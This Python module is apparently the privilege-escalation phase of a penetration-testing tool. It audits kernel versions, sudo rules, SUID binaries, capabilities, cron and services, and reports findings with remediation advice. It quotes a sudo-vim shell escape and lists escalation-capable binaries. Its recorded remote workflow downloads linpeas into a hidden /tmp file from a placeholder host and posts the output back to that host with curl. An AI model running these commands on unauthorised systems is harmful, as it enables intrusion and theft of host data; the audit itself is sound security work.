"""Phase 06 — Privilege Escalation.

Two modes:

  * local (default): audit the machine RedStrike runs on — kernel, SUID, sudo
    rules, capabilities, cron, writable paths — and report what a low-privilege
    user could reach. This is the "am I exposed?" audit.
  * remote: when a foothold is available, generate the transfer + execution plan
    for linpeas/winpeas and parse their output if the operator drops it in.

Nothing here modifies the host.
"""
from __future__ import annotations

import os
import platform
import re
import stat
from pathlib import Path
from typing import List

from ..core import PhaseAgent
from ..models import Phase


KERNEL_RISK = [
    (r"^2\.6\.", "critical", "2.6 kernels have dozens of public LPEs (Dirty COW, etc.)"),
    (r"^3\.(?:[0-9]|1[0-2])\.", "high", "3.0-3.12 kernels are affected by Dirty COW and OverlayFS LPEs"),
    (r"^4\.(?:[0-9]|1[0-9])\.", "high", "4.x kernels carry BPF and Packet Socket LPEs"),
    (r"^5\.(?:[0-8]|1[0-6])\.", "medium", "5.x < 5.16.11 is affected by Dirty Pipe (CVE-2022-0847)"),
]

SUID_RISK = {
    "nmap", "vim", "vi", "find", "bash", "sh", "less", "more", "man", "awk", "perl",
    "python", "python3", "ruby", "tar", "zip", "cp", "mv", "env", "nano", "ed", "ftp",
    "gdb", "node", "php", "docker", "pkexec", "mount", "systemctl", "journalctl",
}


class PrivescAgent(PhaseAgent):
    phase = Phase.PRIVESC
    key = "06"
    title = "Privilege Escalation"
    subtitle = "Local exposure audit + foothold escalation plan"
    active = False
    requires_authorization = False

    def execute(self) -> None:
        self._system_identity()
        self._kernel()
        self._sudo()
        self._suid()
        self._capabilities()
        self._cron()
        self._writable_paths()
        self._services()
        self._peass_plan()

    # ------------------------------------------------------------------ #
    def _system_identity(self) -> None:
        user = os.getenv("USER") or os.getenv("USERNAME") or "unknown"
        self.console.info(f"auditing as {user} on {platform.node() or 'localhost'}")
        facts = {
            "user": user,
            "uid": os.getuid() if hasattr(os, "getuid") else -1,
            "host": platform.node(),
            "kernel": platform.release(),
            "distro": platform.platform(),
        }
        self.ctx.artifacts["audit_host"] = facts
        if facts["uid"] == 0:
            self.console.warn("auditing as root — privilege escalation checks are not meaningful "
                              "for the audited account")

    def _kernel(self) -> None:
        release = platform.release()
        for pattern, severity, rationale in KERNEL_RISK:
            if re.search(pattern, release):
                self.finding(
                    title=f"Outdated kernel {release} — public local privilege escalation risk",
                    severity=severity,
                    phase=self.phase,
                    asset=platform.node() or "local",
                    description=rationale,
                    evidence=f"uname -r => {release}",
                    impact="A local unprivileged user may obtain root via known public exploits.",
                    remediation="Track the distro security channel and keep the kernel patched; "
                                "enable automatic security updates.",
                    cvss_score=7.8, confidence="medium", tool="kernel-audit",
                    cwe=["CWE-1104"], tags=["privesc", "kernel", "local"],
                )
                break

    def _sudo(self) -> None:
        if not self.has_tool("sudo"):
            return
        invocation = self.run_tool(
            ["sudo", "-n", "-l"], "List permitted sudo commands for the current user",
            timeout=20, through_tor=False,
        )
        text = invocation.stdout + invocation.stderr
        if "not allowed" in text.lower() or "password is required" in text.lower():
            self.console.detail("sudo requires a password (or is not permitted)")
            return
        if "NOPASSWD" in text:
            self.finding(
                title="Passwordless sudo rule present",
                severity="high",
                phase=self.phase,
                description="A NOPASSWD sudo entry lets the account run privileged commands "
                            "without re-authentication.",
                evidence=text[:1500],
                impact="Any process running as this user (including a compromised web app) gets "
                       "the listed privileges immediately.",
                remediation="Remove NOPASSWD where possible; restrict allowed binaries to a "
                            "minimal, non-shell-escapable set.",
                cvss_score=7.8, confidence="high", tool="sudo-audit",
                tags=["privesc", "misconfiguration"],
            )
        dangerous = [line for line in text.splitlines()
                     if re.search(r"(ALL|NOPASSWD|\bvi\b|\bvim\b|\bnano\b|\bless\b|\bfind\b"
                                  r"|\bawk\b|\bpython|\bperl\b|\btar\b|\bdocker\b|\bsystemctl\b)",
                                  line)]
        if dangerous:
            self.finding(
                title="sudo grants shell-escape capable commands",
                severity="high",
                phase=self.phase,
                description="The sudoers policy allows binaries documented on GTFOBins as "
                            "privilege-escalation vectors.",
                evidence="\n".join(dangerous[:12]),
                impact="A trivial escape (`sudo vim -c ':!sh'`) yields a root shell.",
                remediation="Replace these with purpose-built wrapper scripts that validate "
                            "arguments, per GTFOBins guidance.",
                cvss_score=7.8, confidence="high", tool="sudo-audit",
                references=["https://gtfobins.github.io"], tags=["privesc"],
            )

    def _suid(self) -> None:
        roots = [Path("/usr/bin"), Path("/usr/sbin"), Path("/bin"), Path("/sbin"),
                 Path("/usr/local/bin")]
        risky: List[str] = []
        for root in roots:
            if not root.exists():
                continue
            for path in root.iterdir():
                try:
                    mode = path.stat().st_mode
                except OSError:
                    continue
                if mode & stat.S_ISUID and path.name in SUID_RISK:
                    risky.append(str(path))
        if risky:
            self.finding(
                title="SUID binaries with known escape techniques",
                severity="high",
                phase=self.phase,
                description="These SUID files appear on GTFOBins; each is a potential root path "
                            "for any local user.",
                evidence="\n".join(risky),
                impact="Local privilege escalation to root is likely achievable.",
                remediation="Remove the SUID bit unless strictly required, and prefer "
                            "capabilities with the narrowest scope.",
                cvss_score=7.8, confidence="medium", tool="suid-audit",
                references=["https://gtfobins.github.io"], tags=["privesc", "suid"],
            )
        self.ctx.artifacts["suid_risky"] = risky

    def _capabilities(self) -> None:
        if not self.has_tool("getcap"):
            return
        invocation = self.run_tool(
            ["getcap", "-r", "/usr/bin", "/usr/sbin", "/usr/local/bin"],
            "Enumerate file capabilities", timeout=120, through_tor=False,
        )
        lines = [l for l in invocation.stdout.splitlines() if l.strip()]
        dangerous = [l for l in lines if re.search(
            r"(cap_setuid|cap_setgid|cap_sys_admin|cap_sys_ptrace|cap_dac_read_search|"
            r"cap_net_raw|cap_net_admin)", l)]
        if dangerous:
            self.finding(
                title="Dangerous Linux capabilities assigned to binaries",
                severity="high",
                phase=self.phase,
                description="Capabilities such as cap_setuid or cap_sys_admin effectively grant "
                            "root-equivalent power.",
                evidence="\n".join(dangerous[:15]),
                impact="cap_setuid alone allows a full root shell via a crafted program.",
                remediation="Drop unnecessary capabilities; use systemd sandboxing and "
                            "least-privilege service users.",
                cvss_score=7.8, confidence="high", tool="getcap", tags=["privesc", "capabilities"],
            )

    def _cron(self) -> None:
        crontabs = [Path("/etc/crontab"), Path("/etc/cron.d")]
        writable: List[str] = []
        for entry in crontabs:
            try:
                if entry.is_file():
                    check = [entry]
                elif entry.is_dir():
                    check = list(entry.iterdir())
                else:
                    continue
            except OSError:
                continue
            for path in check:
                if os.access(path, os.W_OK):
                    writable.append(str(path))
        if writable:
            self.finding(
                title="Writable cron configuration",
                severity="critical",
                phase=self.phase,
                description="Scheduled-task files are writable by a non-root account.",
                evidence="\n".join(writable),
                impact="Any code written here executes as root on the next schedule.",
                remediation="Set root:root ownership with 0644 on cron files and directories.",
                cvss_score=9.1, confidence="high", tool="cron-audit",
                tags=["privesc", "cron", "critical"],
            )

    def _writable_paths(self) -> None:
        suspicious = [Path("/tmp"), Path("/var/tmp"), Path("/dev/shm")]
        results = {}
        for path in suspicious:
            if path.exists():
                results[str(path)] = oct(path.stat().st_mode & 0o777)
        self.console.detail(f"world-writable dirs: {results}")
        self.ctx.artifacts["writable_dirs"] = results

    def _services(self) -> None:
        if not self.has_tool("systemctl"):
            return
        invocation = self.run_tool(
            ["systemctl", "list-units", "--type=service", "--state=running", "--no-pager",
             "--no-legend"], "List running systemd services", timeout=30, through_tor=False,
        )
        units = [l.split()[0] for l in invocation.stdout.splitlines() if l.strip()]
        risky = [u for u in units if re.search(
            r"(docker|containerd|libvirt|snapd|avahi|cups|bluetooth|rpcbind|nfs|smbd|vsftpd)", u)]
        if risky:
            self.finding(
                title="High-risk services running on the audited host",
                severity="medium",
                phase=self.phase,
                description="Services with a history of local exploitation are active: "
                            + ", ".join(risky),
                impact="Docker group membership or libvirt access is root-equivalent.",
                remediation="Disable unused services and restrict socket access via groups.",
                cvss_score=5.5, confidence="high", tool="systemctl",
                tags=["privesc", "services"],
            )

    # ------------------------------------------------------------------ #
    def _peass_plan(self) -> None:
        plan = [
            "# Remote foothold escalation workflow",
            "1. Stage the enumerator (served locally, never from the internet):",
            "   python3 -m http.server 8000 --bind 127.0.0.1",
            "   curl -s http://<your-ip>:8000/linpeas.sh -o /tmp/.lpe && chmod +x /tmp/.lpe",
            "2. Run non-interactively and keep the report out of shell history:",
            "   /tmp/.lpe -a -q > /tmp/.lpe.out 2>/dev/null; curl -X POST --data-binary @/tmp/.lpe.out http://<your-ip>:8000/u",
            "3. Prioritise: kernel + sudo -l + SUID + capabilities + cron + writable services",
            "4. Validate the candidate path manually and screenshot every step",
            "5. Hand the exact path (command, user, timestamp) to the blue team for detection",
        ]
        if self.has_tool("linpeas") and not self.ctx.dry_run:
            self.run_tool(
                ["linpeas.sh", "-a", "-q"], "Run local linpeas audit", timeout=900, through_tor=False
            )
        self.ctx.artifacts["peass_plan"] = plan
        self.console.ok("escalation workflow recorded in the engagement artefacts")
